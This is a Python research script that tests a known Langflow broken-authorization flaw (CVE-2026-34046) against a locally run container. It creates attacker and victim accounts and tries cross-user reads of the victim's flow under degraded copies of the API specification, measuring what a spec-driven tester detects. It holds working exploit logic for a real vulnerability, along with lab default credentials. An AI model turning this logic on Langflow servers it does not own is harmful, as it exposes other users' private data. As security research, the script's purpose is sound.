#!/usr/bin/env python3
"""
run_langflow.py  -  Extension E, real-API check on Langflow (CVE-2026-34046).

WHAT THIS DOES
  Langflow has a known broken object level authorization (BOLA / IDOR) flaw in
  the read-one-flow endpoint (CVE-2026-34046). When authentication is enabled
  (AUTO_LOGIN=false), versions <= 1.5.0 let any logged-in user read another
  user's flow; version 1.5.1 fixed it by scoping the query to the caller.

  This script runs ENTIRELY against a Langflow container on 127.0.0.1 that you
  started yourself. It does not touch any system you do not own. It:
    1. logs in as the superuser and provisions two ordinary users
       (an attacker and a victim) and one flow owned by the victim,
    2. downloads the live OpenAPI specification from /openapi.json and finds the
       real read-one-flow path in it (the spelling varies between versions),
    3. builds the complete specification plus five degraded copies, using the
       SAME degrade_spec.py functions as the main experiment,
    4. for each copy, and with id collection (harvest) off and on, decides what
       to try using the SAME rule as tester/bola_tester.py, sends the request as
       the attacker, and records whether the victim's flow was read,
    5. writes the rows to results/real_api/langflow_results.csv.

  The point is not to attack Langflow. The vulnerable and fixed versions give a
  known ground truth, so we can measure how specification quality and id
  collection change what a spec-driven tester detects on a real API.

PREREQUISITES
  A Langflow container running with authentication on, for example:
    docker run -d --name lf-vuln -p 127.0.0.1:7860:7860 \
      -e LANGFLOW_AUTO_LOGIN=false -e LANGFLOW_SUPERUSER=admin \
      -e LANGFLOW_SUPERUSER_PASSWORD=admin12345 \
      -e LANGFLOW_SECRET_KEY=ext-e-secret \
      -e LANGFLOW_NEW_USER_IS_ACTIVE=true langflowai/langflow:1.5.0

USAGE (run from the repository root)
  python experiment/real_api/run_langflow.py --version 1.5.0
  # then stop that container, start the 1.5.1 one on the same port, and:
  python experiment/real_api/run_langflow.py --version 1.5.1

  Only use this tester on systems you own or have written permission to test.
"""

import argparse
import copy
import csv
import os
import re
import sys

try:
    import requests
except ImportError:
    sys.exit("Please install requests:  pip install requests")

# --- make the main experiment's modules importable ------------------------
HERE = os.path.dirname(os.path.abspath(__file__))        # experiment/real_api
EXPERIMENT_DIR = os.path.dirname(HERE)                    # experiment
REPO_ROOT = os.path.dirname(EXPERIMENT_DIR)               # repo root
sys.path.insert(0, EXPERIMENT_DIR)
sys.path.insert(0, os.path.join(REPO_ROOT, "tester"))

import degrade_spec                                       # noqa: E402
from bola_tester import (_id_param, _example_id, _fill,   # noqa: E402
                         GUESS_MAX, BLIND_GUESS_MAX)

VARIANTS = ("complete", "examples", "schema", "security", "parameters", "endpoint")

ATTACKER = ("attacker_e", "AttackerPass123!")
VICTIM = ("victim_e", "VictimPass123!")


# --------------------------------------------------------------------------
# Langflow provisioning (its real auth, not the testbed's /api/login).
# --------------------------------------------------------------------------
def _login(base, username, password):
    r = requests.post(f"{base}/api/v1/login",
                      data={"username": username, "password": password}, timeout=20)
    r.raise_for_status()
    return r.json()["access_token"]


def _bearer(token):
    return {"Authorization": f"Bearer {token}"}


def _create_user(base, super_token, username, password):
    r = requests.post(f"{base}/api/v1/users/",
                      json={"username": username, "password": password},
                      headers=_bearer(super_token), timeout=20)
    if r.status_code not in (200, 201) and "already exists" not in r.text.lower():
        print(f"    note: create {username} -> {r.status_code} {r.text[:200]}")
    lst = requests.get(f"{base}/api/v1/users/?skip=0&limit=200",
                       headers=_bearer(super_token), timeout=20)
    lst.raise_for_status()
    rows = lst.json()
    rows = rows.get("users", rows) if isinstance(rows, dict) else rows
    for u in rows:
        if u.get("username") == username:
            uid = u.get("id")
            if not u.get("is_active", False):
                requests.patch(f"{base}/api/v1/users/{uid}", json={"is_active": True},
                               headers=_bearer(super_token), timeout=20)
            return uid
    raise SystemExit(f"could not find created user {username} in admin listing")


def _ensure_victim_flow(base, victim_token):
    existing = requests.get(f"{base}/api/v1/flows/",
                            headers=_bearer(victim_token), timeout=20)
    if existing.status_code == 200:
        flows = existing.json()
        flows = flows.get("flows", flows) if isinstance(flows, dict) else flows
        if isinstance(flows, list):
            for f in flows:
                if isinstance(f, dict) and f.get("name") == "ext-e-victim-flow":
                    return f["id"]
    body = {"name": "ext-e-victim-flow", "description": "Extension E victim flow",
            "data": {"nodes": [], "edges": []}}
    r = requests.post(f"{base}/api/v1/flows/", json=body,
                      headers=_bearer(victim_token), timeout=20)
    r.raise_for_status()
    return r.json()["id"]


def provision(base):
    print("  [provision] superuser login")
    super_token = _login(base, os.environ.get("LF_SUPER", "admin"),
                         os.environ.get("LF_SUPER_PASS", "admin12345"))
    print("  [provision] create attacker and victim users")
    _create_user(base, super_token, *ATTACKER)
    _create_user(base, super_token, *VICTIM)
    victim_token = _login(base, *VICTIM)
    attacker_token = _login(base, *ATTACKER)
    flow_id = _ensure_victim_flow(base, victim_token)
    print(f"  [provision] victim flow id = {flow_id}")
    return attacker_token, flow_id


# --------------------------------------------------------------------------
# Specification handling.
# --------------------------------------------------------------------------
def fetch_spec(base):
    r = requests.get(f"{base}/openapi.json", timeout=20)
    r.raise_for_status()
    return r.json()


def discover_target(spec):
    """Find the read-one-flow GET path in the live spec. Its spelling varies by
    version (/api/v1/flow/{id} or /api/v1/flows/{id}), so we locate it rather
    than hard-code it: a GET path that mentions 'flow', ends in a single id
    placeholder, and has exactly one placeholder. The shortest such path is the
    bare read-by-id (not a download or sub-resource)."""
    hits = []
    for p, methods in spec.get("paths", {}).items():
        if "get" not in methods or "flow" not in p.lower():
            continue
        if re.search(r"/\{[^}]+\}/?$", p) and len(re.findall(r"\{[^}]+\}", p)) == 1:
            hits.append(p)
    hits.sort(key=len)
    return hits, (hits[0] if hits else None)


def make_variant(full_spec, variant, target_path):
    spec = copy.deepcopy(full_spec)
    if variant == "complete" or target_path not in spec.get("paths", {}):
        return spec
    degrade_spec._apply_dimension(spec, target_path, variant)
    return spec


# --------------------------------------------------------------------------
# The tester's id-strategy decision, mirrored from bola_tester.test_endpoint.
# own_id is None for a real API (ids are uuids/strings, not small integers), so
# the integer branches never fire, exactly as the tester documents.
# --------------------------------------------------------------------------
def decide_candidates(spec, target_path, harvested):
    paths = spec.get("paths", {})
    if target_path not in paths or "get" not in paths[target_path]:
        return [], "endpoint_absent", None
    op = paths[target_path]["get"]
    param = _id_param(op)
    in_path = re.search(r"\{([^}]+)\}", target_path)
    if param is not None:
        param_name = param.get("name", "id")
        example = _example_id(param)
        declared_type = (param.get("schema") or {}).get("type")
    else:
        param_name = in_path.group(1)
        example = None
        declared_type = None
    if example is not None:
        return [example], "example", param_name
    if harvested is not None:
        return [harvested], "harvested", param_name
    if declared_type == "integer":
        return list(range(1, GUESS_MAX + 1)), "typed_guess", param_name
    if declared_type is None:
        return list(range(1, BLIND_GUESS_MAX + 1)), "blind_guess", param_name
    return [], "no_strategy", param_name


def _describe_body(r):
    """A short, logged marker of what the reply body held, as evidence. The
    vulnerable version returns the victim's flow object (id=...); the patched
    version returns 200 with an empty/null body, so no object reaches the
    attacker."""
    try:
        b = r.json()
    except ValueError:
        return "non-json"
    if b is None:
        return "null"
    if isinstance(b, list):
        return f"list[{len(b)}]"
    if isinstance(b, dict):
        if "id" in b:
            return f"id={str(b['id'])[:8]}"
        if not b:
            return "empty-dict"
        return "dict:" + ",".join(list(b.keys())[:3])
    return type(b).__name__


def attempt(base, attacker_token, target_path, param_name, candidates, victim_flow_id):
    """Oracle: a confirmed cross-user read is a 200 reply whose body is the
    victim's own flow (id matches). A 200 with an empty/null body is NOT a leak,
    which is how the patched version behaves. Also records the body marker."""
    status, returned = None, ""
    for cid in candidates:
        url = base + _fill(target_path, param_name, cid)
        r = requests.get(url, headers=_bearer(attacker_token), timeout=20)
        status = r.status_code
        returned = _describe_body(r)
        if r.status_code == 200:
            try:
                body = r.json()
            except ValueError:
                body = None
            got = body.get("id") if isinstance(body, dict) else None
            if got == victim_flow_id:
                return True, status, returned
    return False, status, returned


def run(base, version, out_path):
    attacker_token, victim_flow_id = provision(base)
    full_spec = fetch_spec(base)
    hits, target_path = discover_target(full_spec)
    print(f"  [spec] flow read-by-id candidates: {hits}")
    print(f"  [spec] using target path: {target_path}")
    if target_path is None:
        sys.exit("No read-one-flow path found in the live spec. Paste the output "
                 "above so the discovery rule can be adjusted.")
    # Describe what the complete spec documents for the id (useful for write-up).
    op = full_spec["paths"][target_path]["get"]
    p = _id_param(op)
    print(f"  [spec] id param type={ (p.get('schema') or {}).get('type') if p else None }, "
          f"example={_example_id(p) if p else None}")

    rows = []
    for variant in VARIANTS:
        spec = make_variant(full_spec, variant, target_path)
        for harvest in (0, 1):
            harvested = victim_flow_id if harvest else None
            candidates, strategy, param_name = decide_candidates(spec, target_path, harvested)
            if candidates:
                detected, status, returned = attempt(base, attacker_token, target_path,
                                                     param_name, candidates, victim_flow_id)
            else:
                detected, status, returned = False, None, ""
            row = {"app": "langflow", "version": version, "variant": variant,
                   "harvest": harvest, "strategy": strategy,
                   "status": status if status is not None else "",
                   "returned": returned, "detected": int(detected)}
            rows.append(row)
            mark = "DETECTED" if detected else "miss    "
            print(f"    {variant:11} harvest={harvest}  {strategy:14} "
                  f"status={row['status']!s:4} body={returned:13} -> {mark}")

    _write_csv(out_path, rows)
    print(f"\n  wrote {len(rows)} rows to {out_path}")


def _write_csv(out_path, rows):
    os.makedirs(os.path.dirname(out_path), exist_ok=True)
    fields = ["app", "version", "variant", "harvest", "strategy", "status", "returned", "detected"]
    existing = []
    if os.path.exists(out_path):
        with open(out_path, newline="", encoding="utf-8") as f:
            existing = [r for r in csv.DictReader(f)
                        if r.get("version") != rows[0]["version"]]
    with open(out_path, "w", newline="", encoding="utf-8") as f:
        w = csv.DictWriter(f, fieldnames=fields)
        w.writeheader()
        for r in existing:
            w.writerow(r)
        for r in rows:
            w.writerow(r)


def main():
    ap = argparse.ArgumentParser(description="Extension E real-API check on Langflow.")
    ap.add_argument("--version", required=True, help='label for the CSV, e.g. "1.5.0"')
    ap.add_argument("--base-url", default="http://127.0.0.1:7860")
    ap.add_argument("--out", default=os.path.join(REPO_ROOT, "results",
                                                  "real_api", "langflow_results.csv"))
    args = ap.parse_args()
    print(f"Langflow Extension E check, version label {args.version}, {args.base_url}")
    run(args.base_url, args.version, args.out)


if __name__ == "__main__":
    main()
